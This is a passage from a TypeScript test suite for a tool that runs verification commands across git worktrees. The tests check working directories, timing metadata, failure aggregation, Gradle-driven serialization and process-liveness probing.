    // A monorepo keeps its manifest in `app/`. Verify commands are written relative to
    // that directory, so running them from the worktree root either fails to find the
    // scripts or silently runs a different project.
    const dir = makeRepo()
    mkdirSync(join(dir, 'app'), { recursive: true })
    writeFileSync(
      join(dir, 'app', 'package.json'),
      JSON.stringify({ name: 'app', scripts: { test: 'true', lint: 'true' } }),
      'utf8',
    )
    git(dir, 'add', '.')
    git(dir, 'commit', '-m', 'nested app')
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v-dir-'))
    temps.push(wtRoot)
    await crew(dir, 1, wtRoot)

    const cwds: string[] = []
    const result = await crewVerify({
      repoRoot: dir,
      run: async (_command, cwd) => {
        cwds.push(cwd)
        return { ok: true, code: 0, stdout: '', stderr: '' }
      },
    })

    assert.equal(result.ok, true)
    assert.ok(cwds.length >= 1, 'the worktree ran at least one verify command')
    assert.ok(
      cwds.every((cwd) => cwd.replace(/\\/g, '/').endsWith('/app')),
      `every command ran from the project directory: ${cwds.join(', ')}`,
    )
    assert.ok(
      result.results.every((worktree) =>
        worktree.commands.every((command) => cwds.includes(command.cwd) && command.exitObserved),
      ),
      'each recorded command keeps the directory it actually ran in',
    )
  })

  test('a supplied verification plan runs declared commands in their own directories', async () => {
    const dir = makeRepo({ go: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v-plan-'))
    temps.push(wtRoot)
    await crew(dir, 1, wtRoot)

    const ran: Array<{ command: string; cwd: string }> = []
    const result = await crewVerify({
      repoRoot: dir,
      verification: () => [
        { cmd: 'npm run verify:ci', dir: 'ci' },
        { cmd: 'npm run verify', dir: '' },
      ],
      run: async (command, cwd) => {
        ran.push({ command, cwd })
        return { ok: true, code: 0, stdout: '', stderr: '' }
      },
    })

    assert.equal(result.ok, true)
    assert.deepEqual(
      ran.map((entry) => entry.command),
      ['npm run verify:ci', 'npm run verify'],
    )
    assert.ok(ran[0]?.cwd.replace(/\\/g, '/').endsWith('/ci'), `declared directory wins: ${ran[0]?.cwd}`)
    assert.ok(
      !ran[1]?.cwd.replace(/\\/g, '/').endsWith('/ci'),
      `repo-root command stays at the worktree root: ${ran[1]?.cwd}`,
    )
    assert.deepEqual(
      result.results[0]?.commands.map((entry) => [entry.command, entry.cwd]),
      ran.map((entry) => [entry.command, entry.cwd]),
      'the evidence records the directories that actually ran',
    )
  })

  test('each command keeps the runner timing metadata used for completion ordering', async () => {
    const dir = makeRepo({ go: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v-timing-'))
    temps.push(wtRoot)
    await crew(dir, 1, wtRoot)

    const result = await crewVerify({
      repoRoot: dir,
      verification: () => [
        { cmd: 'npm test', dir: '' },
        { cmd: 'npm run lint', dir: '' },
      ],
      run: async (command) => ({
        ok: true,
        code: 0,
        stdout: '',
        stderr: '',
        startedAt: command === 'npm test' ? '2026-11-26T10:00:00.000Z' : '2026-11-26T10:00:01.000Z',
        completedAt: command === 'npm test' ? '2026-11-26T10:00:00.500Z' : '2026-11-26T10:00:01.500Z',
      }),
    })
    assert.deepEqual(
      result.results[0]?.commands.map((command) => [command.startedAt, command.completedAt]),
      [
        ['2026-11-26T10:00:00.000Z', '2026-11-26T10:00:00.500Z'],
        ['2026-11-26T10:00:01.000Z', '2026-11-26T10:00:01.500Z'],
      ],
    )
    // An unobserved time stays null instead of being invented.
    const absent = await crewVerify({
      repoRoot: dir,
      verification: () => [{ cmd: 'npm test', dir: '' }],
      run: async () => ({ ok: true, code: 0, stdout: '', stderr: '' }),
    })
    assert.equal(absent.results[0]?.commands[0]?.startedAt, null)
    assert.equal(absent.results[0]?.commands[0]?.completedAt, null)
  })

  test('one failing worktree fails the whole crew', async () => {
    const dir = makeRepo({ go: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v2-'))
    temps.push(wtRoot)
    await crew(dir, 3, wtRoot)

    const result = await crewVerify({
      repoRoot: dir,
      run: async (_command, cwd) =>
        cwd.includes('local-2')
          ? { ok: false, code: 1, stdout: '', stderr: 'FAIL local-2' }
          : { ok: true, code: 0, stdout: '', stderr: '' },
    })
    // A green aggregate must never hide a red member.
    assert.equal(result.ok, false)
    assert.equal(result.results.filter((r) => r.ok).length, 2)
    assert.equal(result.results.find((r) => !r.ok)?.key, 'local-2')
    const failed = result.results.find((r) => !r.ok)
    assert.equal(failed?.commands[0]?.exitObserved, true)
  })

  test('an unobserved launch failure is not a real exit code', async () => {
    const dir = makeRepo({ go: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v-unobserved-'))
    temps.push(wtRoot)
    await crew(dir, 1, wtRoot)

    const result = await crewVerify({
      repoRoot: dir,
      run: async () => ({ ok: false, code: 1, stdout: '', stderr: 'spawn ENOENT', exitObserved: false }),
    })
    assert.equal(result.ok, false)
    assert.equal(result.results[0]?.commands[0]?.exitObserved, false)
  })

  test('stops at the first failing command in a worktree', async () => {
    const dir = makeRepo({ npm: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v3-'))
    temps.push(wtRoot)
    await crew(dir, 1, wtRoot)

    const ran: string[] = []
    await crewVerify({
      repoRoot: dir,
      run: async (command) => {
        ran.push(command)
        return { ok: false, code: 1, stdout: '', stderr: 'boom' }
      },
    })
    assert.equal(ran.length, 1, 'running lint after a failed test is wasted time')
  })

  test('a vanished worktree is skipped, not failed', async () => {
    const dir = makeRepo({ go: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v4-'))
    temps.push(wtRoot)
    await crew(dir, 2, wtRoot)
    const claim = readClaims(dir).claims.find((c) => c.key === 'local-1')
    rmSync(claim?.worktreePath ?? '', { recursive: true, force: true })

    const result = await crewVerify({
      repoRoot: dir,
      run: async () => ({ ok: true, code: 0, stdout: '', stderr: '' }),
    })
    assert.equal(result.results.length, 1)
    assert.equal(result.skipped.length, 1)
    assert.match(result.skipped[0]?.reason ?? '', /worktree is gone/)
  })

  test('the cache policy is applied and reported', async () => {
    const dir = makeRepo({ gradle: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v5-'))
    temps.push(wtRoot)
    await crew(dir, 2, wtRoot)

    let inFlight = 0
    let peak = 0
    const result = await crewVerify({
      repoRoot: dir,
      run: async () => {
        inFlight++
        peak = Math.max(peak, inFlight)
        await new Promise((r) => setTimeout(r, 20))
        inFlight--
        return { ok: true, code: 0, stdout: '', stderr: '' }
      },
    })
    assert.equal(result.concurrency.jobs, 1)
    assert.equal(peak, 1, 'a Gradle crew must not run two builds at once')
  })

  test('mixed stacks serialize the whole crew, not just the first worktree', async () => {
    // The first worktree is Go (safe, content-addressed cache) but the later ones are
    // Gradle (shared mutable cache). The concurrency decision must account for every
    // worktree, so the crew serializes even though runnable[0] is safe.
    const dir = mkdtempSync(join(tmpdir(), 'anvil-m5v-mixed-'))
    temps.push(dir)
    git(dir, 'init', '--initial-branch=main')
    git(dir, 'config', 'user.email', 't@e.com')
    git(dir, 'config', 'user.name', 'T')
    writeFileSync(join(dir, 'README.md'), '# repo\n', 'utf8')
    git(dir, 'add', '.')
    git(dir, 'commit', '-m', 'init')

    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v-mixed-wt-'))
    temps.push(wtRoot)
    const goDir = join(wtRoot, 'go')
    const gradleA = join(wtRoot, 'gradle-a')
    const gradleB = join(wtRoot, 'gradle-b')
    mkdirSync(goDir, { recursive: true })
    mkdirSync(gradleA, { recursive: true })
    mkdirSync(gradleB, { recursive: true })
    writeFileSync(join(goDir, 'go.mod'), 'module acme/r\n\ngo 1.22\n', 'utf8')
    writeFileSync(join(gradleA, 'build.gradle.kts'), 'plugins { }\n', 'utf8')
    writeFileSync(join(gradleB, 'build.gradle.kts'), 'plugins { }\n', 'utf8')

    const now = new Date().toISOString()
    writeClaims(dir, {
      schemaVersion: 1,
      claims: [1, 2, 3].map((n) => ({
        key: `local-${n}`,
        ticket: { provider: 'local', id: String(n), key: `local-${n}` },
        branch: `feat/task-${n}`,
        baseBranch: 'main',
        baseRef: 'main',
        worktreePath: n === 1 ? goDir : n === 2 ? gradleA : gradleB,
        worktreeId: null,
        state: 'active',
        createdAt: now,
      })),
    })

    let inFlight = 0
    let peak = 0
    const result = await crewVerify({
      repoRoot: dir,
      jobs: 3,
      run: async () => {
        inFlight++
        peak = Math.max(peak, inFlight)
        await new Promise((r) => setTimeout(r, 20))
        inFlight--
        return { ok: true, code: 0, stdout: '', stderr: '' }
      },
    })

    assert.equal(result.concurrency.jobs, 1, 'a Gradle worktree anywhere serializes the crew')
    assert.equal(peak, 1, 'no two Gradle builds run at once')
    assert.match(result.concurrency.reason, /Gradle/)
    assert.equal(new Set(result.concurrency.rules.map((rule) => rule.match)).size, result.concurrency.rules.length)
  })

  test('--force-parallel overrides the cache policy', async () => {
    const dir = makeRepo({ gradle: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v6-'))
    temps.push(wtRoot)
    await crew(dir, 3, wtRoot)

    let peak = 0
    let inFlight = 0
    const result = await crewVerify({
      repoRoot: dir,
      jobs: 3,
      forceParallel: true,
      run: async () => {
        inFlight++
        peak = Math.max(peak, inFlight)
        await new Promise((r) => setTimeout(r, 25))
        inFlight--
        return { ok: true, code: 0, stdout: '', stderr: '' }
      },
    })
    assert.equal(result.concurrency.jobs, 3)
    assert.equal(peak, 3)
    assert.match(result.concurrency.reason, /overridden/)
  })

  test('--jobs is bounded even without an override', async () => {
    const dir = makeRepo({ go: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v7-'))
    temps.push(wtRoot)
    await crew(dir, 4, wtRoot)

    let peak = 0
    let inFlight = 0
    await crewVerify({
      repoRoot: dir,
      jobs: 2,
      run: async () => {
        inFlight++
        peak = Math.max(peak, inFlight)
        await new Promise((r) => setTimeout(r, 20))
        inFlight--
        return { ok: true, code: 0, stdout: '', stderr: '' }
      },
    })
    assert.ok(peak <= 2, `peak was ${peak}`)
  })

  test('a worktree with no verify command is reported, not silently passed', async () => {
    const dir = makeRepo()
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v8-'))
    temps.push(wtRoot)
    await crew(dir, 1, wtRoot)
    const result = await crewVerify({
      repoRoot: dir,
      run: async () => {
        throw new Error('must not run')
      },
    })
    assert.equal(result.ok, false)
    assert.match(result.results[0]?.error ?? '', /no verify command/)
  })

  test('only the named keys are verified', async () => {
    const dir = makeRepo({ go: true })
    const wtRoot = mkdtempSync(join(tmpdir(), 'anvil-m5v9-'))
    temps.push(wtRoot)
    await crew(dir, 3, wtRoot)
    const result = await crewVerify({
      repoRoot: dir,
      keys: ['local-2'],
      run: async () => ({ ok: true, code: 0, stdout: '', stderr: '' }),
    })
    assert.deepEqual(
      result.results.map((r) => r.key),
      ['local-2'],
    )
  })
})

describe('isProcessAlive', () => {
  test('reports this process as alive', () => {
    assert.equal(isProcessAlive(process.pid), true)
  })

  test('reports a pid that cannot exist as dead', () => {
    // Above the usual pid_max on Linux; on Windows a huge pid is simply not found.
    assert.equal(isProcessAlive(2 ** 30), false)
  })
})

describe('probeProcessLiveness', () => {
  const failWith = (code: string) => {
    return (): void => {
      throw Object.assign(new Error(code), { code })
    }
  }

  test('a successful probe and EPERM mean alive', () => {
    assert.equal(
      probeProcessLiveness(123, () => {}),
      'alive',
    )
    assert.equal(probeProcessLiveness(123, failWith('EPERM')), 'alive')
  })

  test('ESRCH means confirmed not running', () => {
    assert.equal(probeProcessLiveness(123, failWith('ESRCH')), 'not-running')
  })

  test('any other probe error is unknown, not absence', () => {
    assert.equal(probeProcessLiveness(123, failWith('EINVAL')), 'unknown')
    assert.equal(
      probeProcessLiveness(123, () => {
        throw new Error('the probe itself broke')
      }),
      'unknown',
    )
    assert.equal(
      probeProcessLiveness(0, () => {}),
      'unknown',
      'an invalid PID is never a live process',
    )
  })
})
